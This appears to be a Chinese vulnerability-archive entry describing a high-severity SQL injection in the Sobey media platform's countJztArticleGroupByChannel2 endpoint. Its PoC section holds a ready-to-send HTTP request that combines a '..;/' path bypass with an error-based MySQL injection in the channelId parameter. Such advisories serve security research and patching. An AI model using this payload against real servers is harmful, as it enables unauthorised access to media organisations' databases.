---
title: 索贝融媒体 /sobey-mchEditor/mch/Jzt/statistics/countJztArticleGroupByChannel2 SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 索贝
product: 索贝融媒体
published: '2025-10-10'
poc: Public
language: http
source: https://gobysec.net/updates#Sobey
biupoc_url: https://poc.biu.life/ti/THsyjCRYVV1zzRZcc_-CZ1gX38CFbNiYTf4EDMnviYIP4gvS1bt9WW1yUS1BGaDclJQDe5b9BUXM2G7GfWRbJUroSxhODH3zqFHshriH09pC3VGusjbwslxb7lAVRxG5mPpHU7LJEWsoiB9xQYbyUmPt2C9qX39qbPQ
references:
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/11
- https://mrxn.net/jswz/page/12
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
---

# 索贝融媒体 /sobey-mchEditor/mch/Jzt/statistics/countJztArticleGroupByChannel2 SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/THsyjCRYVV1zzRZcc_-CZ1gX38CFbNiYTf4EDMnviYIP4gvS1bt9WW1yUS1BGaDclJQDe5b9BUXM2G7GfWRbJUroSxhODH3zqFHshriH09pC3VGusjbwslxb7lAVRxG5mPpHU7LJEWsoiB9xQYbyUmPt2C9qX39qbPQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：索贝融媒体
- **收录日期**：2025-10-10
- **PoC 状态**：Public

## 描述

索贝融媒体是一款面向媒体行业的综合业务系统，主要用于新闻内容管理和发布。该产品中的/sobey-mchEditor/mch/Jzt/statistics/countJztArticleGroupByChannel2接口存在SQL注入漏洞，由于未对channelId和ID参数进行充分过滤，攻击者可通过构造恶意SQL语句获取数据库敏感信息，可能导致数据库被完全控制。

## PoC

```http
GET /sobey-mchEditor/js/..;/mch/Jzt/statistics/countJztArticleGroupByChannel2?siteCode=&token=&userCode=admin&channelId=1&catalogid=1&channelId=1+AND+GTID_SUBSET%28CONCAT%280x7e%2C%28SELECT+%28ELT%281709%3D1709%2C1%29%29%29%2Cmd5%281%29%29%2C1709%29 HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36
```

独立文件：[`pocs/2025/2025_索贝融媒体-sobey-mcheditor-mch-jzt-statistics-countjztarticlegroupbychannel2-sql-注入漏洞.http`](../../pocs/2025/2025_索贝融媒体-sobey-mcheditor-mch-jzt-statistics-countjztarticlegroupbychannel2-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Sobey
- https://mrxn.net/jswz/sobey-Jzt-statistics-countJztArticleGroupByChannel2-sqli.html
- https://mrxn.net/tag/%E6%BC%8F%E6%B4%9E/page/11
- https://mrxn.net/jswz/page/12
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
